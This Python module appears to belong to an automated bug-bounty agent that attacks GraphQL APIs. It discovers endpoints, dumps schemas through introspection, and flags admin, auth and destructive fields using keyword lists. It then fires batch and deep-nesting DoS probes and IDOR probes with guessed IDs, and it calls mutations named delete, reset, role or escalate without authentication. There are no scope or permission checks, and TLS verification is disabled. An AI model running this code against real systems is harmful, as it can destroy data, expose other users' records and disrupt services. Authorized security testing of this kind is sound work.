"""
Bug Bounty Agent - GraphQL Introspection & Attack
Dump the entire API schema. Find hidden mutations. Test every resolver for IDOR.
GraphQL is like giving hackers a map of your entire backend.
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass


import asyncio
import json
import logging
import re
from typing import Optional

import httpx

from config import REQUEST_TIMEOUT, MAX_CONCURRENT

logger = logging.getLogger(__name__)


# Common GraphQL endpoints
GRAPHQL_ENDPOINTS = [
    "/graphql", "/graphiql", "/gql", "/api/graphql",
    "/api/gql", "/v1/graphql", "/v2/graphql",
    "/query", "/api/query", "/graphql/console",
    "/altair", "/playground",
]

# Introspection query (full schema dump)
INTROSPECTION_QUERY = """
query IntrospectionQuery {
  __schema {
    queryType { name }
    mutationType { name }
    types {
      name
      kind
      description
      fields(includeDeprecated: true) {
        name
        description
        args {
          name
          type { name kind ofType { name kind } }
          defaultValue
        }
        type { name kind ofType { name kind ofType { name kind } } }
        isDeprecated
        deprecationReason
      }
      inputFields {
        name
        type { name kind ofType { name kind } }
        defaultValue
      }
      enumValues(includeDeprecated: true) {
        name
        description
        isDeprecated
      }
    }
  }
}
"""

# Simple introspection (lighter)
SIMPLE_INTROSPECTION = '{"query": "{ __schema { types { name fields { name } } } }"}'

# Batch query for DoS testing
BATCH_QUERY = [{"query": "{ __typename }"}] * 100


async def find_graphql_endpoint(domain: str) -> Optional[str]:
    """Discover GraphQL endpoints."""
    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"

    async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:
        for path in GRAPHQL_ENDPOINTS:
            url = f"{base_url}{path}"
            try:
                # Try POST with introspection
                resp = await client.post(
                    url,
                    json={"query": "{ __typename }"},
                    headers={"Content-Type": "application/json"},
                )

                if resp.status_code == 200:
                    body = resp.content.decode('utf-8', errors='replace')
                    if "__typename" in body or '"data"' in body:
                        return url

                # Try GET
                resp = await client.get(f"{url}?query={{__typename}}")
                if resp.status_code == 200 and ("__typename" in resp.content.decode('utf-8', errors='replace') or '"data"' in resp.content.decode('utf-8', errors='replace')):
                    return url

            except Exception:
                pass

    return None


async def run_introspection(endpoint: str) -> dict:
    """Run full introspection query to dump the schema."""
    async with httpx.AsyncClient(verify=False, timeout=30) as client:
        try:
            resp = await client.post(
                endpoint,
                json={"query": INTROSPECTION_QUERY},
                headers={"Content-Type": "application/json"},
            )

            if resp.status_code == 200:
                data = resp.json()
                if "data" in data and "__schema" in data.get("data", {}):
                    return data["data"]["__schema"]
        except Exception:
            pass

    return None


def analyze_schema(schema: dict) -> dict:
    """Analyze the GraphQL schema for interesting attack vectors."""
    analysis = {
        "queries": [],
        "mutations": [],
        "admin_endpoints": [],
        "auth_endpoints": [],
        "file_endpoints": [],
        "user_data_endpoints": [],
        "dangerous_mutations": [],
        "sensitive_fields": [],
        "total_types": 0,
        "total_fields": 0,
    }

    if not schema:
        return analysis

    types = schema.get("types", [])
    analysis["total_types"] = len(types)

    query_type_name = schema.get("queryType", {}).get("name", "Query")
    mutation_type_name = schema.get("mutationType", {}).get("name", "Mutation") if schema.get("mutationType") else None

    for type_info in types:
        name = type_info.get("name", "")
        kind = type_info.get("kind", "")
        fields = type_info.get("fields") or []

        # Skip internal types
        if name.startswith("__"):
            continue

        for field in fields:
            fname = field.get("name", "")
            analysis["total_fields"] += 1

            field_entry = {
                "type": name,
                "field": fname,
                "args": [a.get("name", "") for a in (field.get("args") or [])],
            }

            # Categorize
            fl = fname.lower()

            if name == query_type_name:
                analysis["queries"].append(field_entry)

            if name == mutation_type_name:
                analysis["mutations"].append(field_entry)

                # Dangerous mutations
                if any(w in fl for w in ["delete", "remove", "destroy", "drop", "reset", "admin", "role", "permission", "escalate"]):
                    analysis["dangerous_mutations"].append(field_entry)

            # Admin-related
            if any(w in fl for w in ["admin", "staff", "internal", "manage", "config", "setting", "dashboard"]):
                analysis["admin_endpoints"].append(field_entry)

            # Auth-related
            if any(w in fl for w in ["login", "register", "auth", "token", "password", "reset", "session", "oauth"]):
                analysis["auth_endpoints"].append(field_entry)

            # File operations
            if any(w in fl for w in ["upload", "file", "image", "document", "attachment", "media"]):
                analysis["file_endpoints"].append(field_entry)

            # User data
            if any(w in fl for w in ["user", "profile", "account", "email", "phone", "address", "payment"]):
                analysis["user_data_endpoints"].append(field_entry)

            # Sensitive fields
            if any(w in fl for w in ["password", "secret", "token", "key", "ssn", "credit", "hash"]):
                analysis["sensitive_fields"].append(field_entry)

    return analysis


async def test_graphql_attacks(endpoint: str, analysis: dict) -> dict:
    """
    Test GraphQL-specific attacks:
    1. Batch query DoS
    2. Deep nesting DoS
    3. IDOR on queries with ID arguments
    4. Mutation abuse (unauthorized access)
    """
    results = {"findings": [], "tested": 0}

    async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:

        # Attack 1: Batch query DoS
        try:
            resp = await client.post(
                endpoint,
                json=BATCH_QUERY,
                headers={"Content-Type": "application/json"},
            )
            results["tested"] += 1

            if resp.status_code == 200:
                try:
                    data = resp.json()
                    if isinstance(data, list) and len(data) > 50:
                        results["findings"].append({
                            "type": "GraphQL Batch Query (DoS Risk)",
                            "severity": "medium",
                            "location": endpoint,
                            "evidence": f"Server processes {len(data)} batched queries in a single request. Attacker can amplify requests for DoS.",
                            "payload": "100 batched { __typename } queries",
                            "remediation": "Limit batch query count. Implement query complexity analysis.",
                        })
                except Exception:
                    pass
        except Exception:
            pass

        # Attack 2: Deep nesting DoS
        try:
            # Build deeply nested query
            depth = 10
            deep_query = "{ __typename "
            for i in range(depth):
                deep_query += "... on Query { __typename "
            deep_query += "}" * (depth + 1)

            resp = await client.post(
                endpoint,
                json={"query": deep_query},
                headers={"Content-Type": "application/json"},
            )
            results["tested"] += 1

            if resp.status_code == 200:
                results["findings"].append({
                    "type": "GraphQL Deep Nesting Allowed",
                    "severity": "low",
                    "location": endpoint,
                    "evidence": f"Server allows deeply nested queries (depth {depth}). Could be used for resource exhaustion.",
                    "payload": f"Nested query depth {depth}",
                    "remediation": "Implement query depth limiting. Use query complexity scoring.",
                })
        except Exception:
            pass

        # Attack 3: IDOR on queries with ID args
        for query in analysis.get("queries", [])[:10]:
            if "id" in [a.lower() for a in query.get("args", [])]:
                # Try accessing with different IDs
                qname = query["field"]
                for test_id in ["1", "2", "0", "admin"]:
                    try:
                        q = f'{{ {qname}(id: "{test_id}") {{ __typename }} }}'
                        resp = await client.post(
                            endpoint,
                            json={"query": q},
                            headers={"Content-Type": "application/json"},
                        )
                        results["tested"] += 1

                        if resp.status_code == 200 and '"data"' in resp.content.decode('utf-8', errors='replace') and '"errors"' not in resp.content.decode('utf-8', errors='replace'):
                            results["findings"].append({
                                "type": "GraphQL IDOR",
                                "severity": "high",
                                "location": f"{endpoint} ({qname})",
                                "evidence": f"Query '{qname}' with id={test_id} returns data without authorization check.",
                                "payload": q,
                                "remediation": f"Add authorization check to '{qname}' resolver. Verify user owns the requested object.",
                            })
                            break

                    except Exception:
                        pass

        # Attack 4: Test dangerous mutations
        for mutation in analysis.get("dangerous_mutations", [])[:5]:
            mname = mutation["field"]
            try:
                q = f'mutation {{ {mname} {{ __typename }} }}'
                resp = await client.post(
                    endpoint,
                    json={"query": q},
                    headers={"Content-Type": "application/json"},
                )
                results["tested"] += 1

                if resp.status_code == 200 and '"errors"' not in resp.content.decode('utf-8', errors='replace'):
                    results["findings"].append({
                        "type": "Unauthorized Mutation Access",
                        "severity": "high",
                        "location": f"{endpoint} (mutation: {mname})",
                        "evidence": f"Dangerous mutation '{mname}' is accessible without authentication.",
                        "payload": q,
                        "remediation": f"Add authentication and authorization to '{mname}' mutation.",
                    })

            except Exception:
                pass

    return results


async def hunt_graphql(domain: str) -> dict:
    """Full GraphQL hunting pipeline."""
    # Step 1: Find endpoint
    endpoint = await find_graphql_endpoint(domain)

    if not endpoint:
        return {"findings": [], "tested": 0, "endpoint": None, "note": "No GraphQL endpoint found"}

    result = {
        "endpoint": endpoint,
        "findings": [],
        "tested": 0,
    }

    # Step 2: Introspection
    schema = await run_introspection(endpoint)

    if schema:
        result["findings"].append({
            "type": "GraphQL Introspection Enabled",
            "severity": "medium",
            "location": endpoint,
            "evidence": f"Full schema introspection is enabled. Exposes all queries, mutations, types, and fields.",
            "payload": "IntrospectionQuery",
            "remediation": "Disable introspection in production. Use persisted queries.",
        })

        # Step 3: Analyze
        analysis = analyze_schema(schema)
        result["schema_analysis"] = analysis

        # Step 4: Attack
        attack_results = await test_graphql_attacks(endpoint, analysis)
        result["findings"].extend(attack_results["findings"])
        result["tested"] += attack_results["tested"]
    else:
        result["note"] = "Introspection disabled (good security practice)"

    return result
